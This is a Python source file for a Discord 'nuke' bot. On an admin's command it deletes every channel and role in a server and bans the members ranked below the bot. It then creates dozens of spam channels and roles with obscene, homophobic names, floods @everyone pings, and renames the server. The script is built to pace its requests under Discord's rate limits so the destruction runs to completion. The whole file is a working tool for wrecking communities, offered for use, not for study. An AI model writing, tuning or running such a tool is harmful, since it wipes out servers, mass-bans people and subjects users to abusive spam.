# language: Python, file: nuke_fast.py
# Global rate-limit paced build (Jalapeño-style token bucket).
# Stays under Discord's global 50 req/s cap — no global 429s.

import asyncio
import os
import sys
import time

import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[nuke] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix="\u200b", intents=intents, help_command=None)

CHANNEL_NAMES = [
    "🔥-𝐔𝐍𝐃𝐄𝐑-𝐓𝐇𝐄-𝐏𝐎𝐖𝐄𝐑-𝐎𝐅-𝐃𝐎𝐅𝐓-😂",
    "🏳️‍🌈-𝐅𝐔𝐂𝐊𝐄𝐃-𝐁𝐘-𝐃𝐀𝐃𝐃𝐘-𝐃𝐎𝐅𝐓-𝐋𝐌𝐀𝐎-😂",
]
ROLE_NAME = "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂"
SERVER_NAME = "😘 𝑱𝒖𝒔𝒕 𝒅𝒆𝒍𝒆𝒕𝒆 𝒕𝒉𝒊𝒔 𝒔𝒆𝒓𝒗𝒆𝒓 🥀"

GIF_URL = "https://tenor.com/lnY9nliO0Bu.gif"
DM_GIF_URL = "https://tenor.com/nvMw84vtJFn.gif"
SERVER_ICON_URL = None
SERVER_ICON_FILE = "icon.png"

ASCII_ART = """```
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⡷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⣠⣶⣀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⣀⣿⣿⣿⣿⣿⣿⠟⠀⠀⠀⠀⠀⢀⣼⣿⣿⣿⣤⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠻⣿⣿⣿⣿⣿⣧⡀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⣿⣷⣄⡀⠀⠀⠀⠀
⠀⠀⠀⣀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣷⣀⣰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣆⠀⠀⠀
⠀⢀⣴⣿⣦⡀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠙⢿⣿⣿⣿⣿⣷⣄⠀
⢴⣿⣿⣿⣿⣷⣆⠀⠀⠀⠀⠀⠈⣿⣿⣿⣿⣿⣿⣿⡋⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣷
⠀⠙⢿⣿⣿⣿⣿⣿⣤⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠀⠀⠙⢿⣿⠟⠁
⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠻⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠀⠈⠁⠀⠀
⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣦⡀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠙⣿⣿⣿⣿⠋⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⡟⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⠟⠁⠀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠰⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
```"""

PING_MSG = (
    ASCII_ART + "\n"
    "# GET FUCKED BY DOFTS\n"
    + GIF_URL + "\n"
    "@everyone @here BEST NUKE BOT LMAO SUCH A GOOD DIGGERS"
)

# ── GLOBAL RATE LIMITER ─────────────────────────────────────────────
# Discord's global cap is ~50 req/sec per bot token.
# Target ~28 req/sec so we stay comfortably under and never trip the
# global 429 that stalls the whole run.
GLOBAL_RATE = 28.0          # requests per second allowed
_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE

async def gate():
    """Await until at least 1/GLOBAL_RATE seconds have passed."""
    global _last_request
    async with _gate_lock:
        now = time.monotonic()
        wait = _min_interval - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()

# Pacing
PINGS_PER_CHANNEL = 20
BURST_SIZE = 10
BURST_GAP = 0.15
CHANNEL_COUNT = 60
ROLE_COUNT = 30
FLOOD_CONCURRENCY = 12

bg_tasks = []


async def safe_send(channel, content):
    for attempt in range(4):
        await gate()
        try:
            await channel.send(
                content,
                allowed_mentions=discord.AllowedMentions(
                    everyone=True, users=True, roles=True
                ),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(getattr(e, "retry_after", 0.5))
                continue
            return False
        except discord.Forbidden:
            return False
        except Exception:
            await asyncio.sleep(0.2)
    return False


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=3):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item)
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        await asyncio.sleep(getattr(e, "retry_after", 0.5))
                        continue
                    raise

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between)
    return ok, fail


async def ping_channel(channel):
    for i in range(0, PINGS_PER_CHANNEL, BURST_SIZE):
        size = min(BURST_SIZE, PINGS_PER_CHANNEL - i)
        await asyncio.gather(*(safe_send(channel, PING_MSG) for _ in range(size)))
        if i + BURST_SIZE < PINGS_PER_CHANNEL:
            await asyncio.sleep(BURST_GAP)


async def flood_all_channels(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)
    async def one(ch):
        async with sem:
            try:
                await ping_channel(ch)
            except Exception as e:
                print(f"[flood] channel err: {type(e).__name__}: {e}")
    await asyncio.gather(*(one(ch) for ch in channels))


async def get_icon_bytes():
    if SERVER_ICON_URL:
        try:
            async with aiohttp.ClientSession() as s:
                async with s.get(SERVER_ICON_URL) as resp:
                    if resp.status == 200:
                        return await resp.read()
        except Exception as e:
            print(f"[icon] url fetch failed: {e}")
    if os.path.exists(SERVER_ICON_FILE):
        try:
            with open(SERVER_ICON_FILE, "rb") as f:
                return f.read()
        except Exception as e:
            print(f"[icon] file read failed: {e}")
    return None


async def nuke(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    # 1. Delete channels
    channels = list(guild.channels)
    async def del_ch(ch):
        await gate()
        await ch.delete(reason=f"nuke by {invoker}")
    stats["channels_deleted"], _ = await run_batched(
        del_ch, channels, batch_size=6, sleep_between=0.4
    )

    # 2. Delete roles
    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await gate()
        await r.delete(reason=f"nuke by {invoker}")
    stats["roles_deleted"], _ = await run_batched(
        del_role, roles, batch_size=3, sleep_between=0.6, per_item=0.1
    )

    # 3. Ban members
    me = guild.me
    targets = [
        m for m in guild.members
        if m.id != bot.user.id and m.top_role < me.top_role
    ]
    async def ban_member(m):
        await gate()
        await m.ban(reason=f"nuke by {invoker}", delete_message_days=7)
    stats["banned"], _ = await run_batched(
        ban_member, targets, batch_size=4, sleep_between=0.5, per_item=0.1
    )

    # 4. Create spam channels
    created_channels = []
    async def make_ch(n):
        await gate()
        name = CHANNEL_NAMES[n % len(CHANNEL_NAMES)]
        ch = await guild.create_text_channel(name)
        created_channels.append(ch)
        return ch
    stats["channels_created"], _ = await run_batched(
        make_ch, list(range(CHANNEL_COUNT)),
        batch_size=6, sleep_between=0.4
    )

    # 5. Flood pings in background (global gate keeps token under 429)
    t = asyncio.create_task(flood_all_channels(created_channels))
    bg_tasks.append(t)
    t.add_done_callback(lambda task: bg_tasks.discard(task) if task in bg_tasks else None)

    # 6. Create spam roles
    async def make_role(_n):
        await gate()
        return await guild.create_role(
            name=ROLE_NAME, colour=discord.Colour.random()
        )
    stats["roles_created"], _ = await run_batched(
        make_role, list(range(ROLE_COUNT)),
        batch_size=3, sleep_between=0.6, per_item=0.1
    )

    # 7. Rename server + set icon
    icon_bytes = await get_icon_bytes()
    await gate()
    try:
        if icon_bytes:
            await guild.edit(name=SERVER_NAME, icon=icon_bytes)
        else:
            await guild.edit(name=SERVER_NAME)
    except (discord.Forbidden, discord.HTTPException):
        try:
            await guild.edit(name=SERVER_NAME)
        except (discord.Forbidden, discord.HTTPException):
            pass

    # 8. Final announcement
    try:
        announcement_ch = guild.text_channels[0] if guild.text_channels else None
        if announcement_ch:
            burst = (
                ASCII_ART + "\n"
                "# GET FUCKED BY DOFTS\n"
                + GIF_URL + "\n"
                "@everyone @here\n"
                f"**by** {invoker} · del: {stats['channels_deleted']} ch / "
                f"{stats['roles_deleted']} rl · banned: {stats['banned']}"
            )
            for _ in range(10):
                await safe_send(announcement_ch, burst)
    except (discord.Forbidden, discord.HTTPException, IndexError):
        pass

    return stats


class ConfirmView(discord.ui.View):
    def __init__(self, author: discord.Member):
        super().__init__(timeout=30)
        self.author = author
        self.confirmed = False

    @discord.ui.button(label="YES — nuke it", style=discord.ButtonStyle.danger)
    async def yes(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        self.confirmed = True
        await interaction.response.defer()
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.secondary)
    async def no(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        await interaction.response.defer()
        self.stop()


def build_confirm_embed(guild: discord.Guild) -> discord.Embed:
    embed = discord.Embed(
        title="⚠️ ARE YOU SURE YOU WANT TO NUKE THIS SERVER?",
        description=f"Target: **{guild.name}** (`{guild.id}`)\nClick **YES** within 30 seconds to proceed.",
        color=discord.Color.red(),
    )
    embed.add_field(
        name="What will happen:",
        value=(
            f"• Delete **{len(guild.channels)}** channels\n"
            f"• Delete **{len([r for r in guild.roles if not r.is_default() and not r.managed])}** roles\n"
            f"• Ban **{len(guild.members)}** members (below bot role)\n"
            f"• Create **{CHANNEL_COUNT}** spam channels (alternating 2 names)\n"
            f"• Create **{ROLE_COUNT}** spam roles named `{ROLE_NAME}`\n"
            f"• Flood **{PINGS_PER_CHANNEL}x** pings per channel across **{CHANNEL_COUNT}** channels\n"
            f"• Rename server to **{SERVER_NAME}**\n"
            f"• Set server icon from `icon.png`\n"
            f"• DM you `Done boss just nuked **server name**` + GIF"
        ),
        inline=False,
    )
    embed.set_footer(text="This confirmation is only visible to you.")
    return embed


@bot.tree.command(name="nuke", description="Nuke this server (admin only)")
@app_commands.default_permissions(administrator=True)
@app_commands.guild_only()
async def nuke_cmd(interaction: discord.Interaction):
    if not interaction.user.guild_permissions.administrator:
        await interaction.response.send_message("need Administrator.", ephemeral=True)
        return

    view = ConfirmView(interaction.user)
    embed = build_confirm_embed(interaction.guild)
    await interaction.response.send_message(embed=embed, view=view, ephemeral=True)

    await view.wait()
    if not view.confirmed:
        try:
            await interaction.edit_original_response(content="cancelled.", embed=None, view=None)
        except discord.HTTPException:
            pass
        return

    await interaction.edit_original_response(content="💀 nuking…", embed=None, view=None)

    guild_name = interaction.guild.name
    stats = await nuke(interaction.guild, interaction.user)

    try:
        await interaction.edit_original_response(content=f"☠️ nuke complete: {stats}")
    except discord.HTTPException:
        pass

    try:
        await interaction.user.send(f"Done boss just nuked **{guild_name}**\n{DM_GIF_URL}")
    except discord.Forbidden:
        pass


@bot.event
async def setup_hook():
    try:
        synced = await bot.tree.sync()
        print(f"[nuke] synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[nuke] sync failed: {e}")


@bot.event
async def on_ready():
    print(f"[nuke] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")


if __name__ == "__main__":
    bot.run(TOKEN)
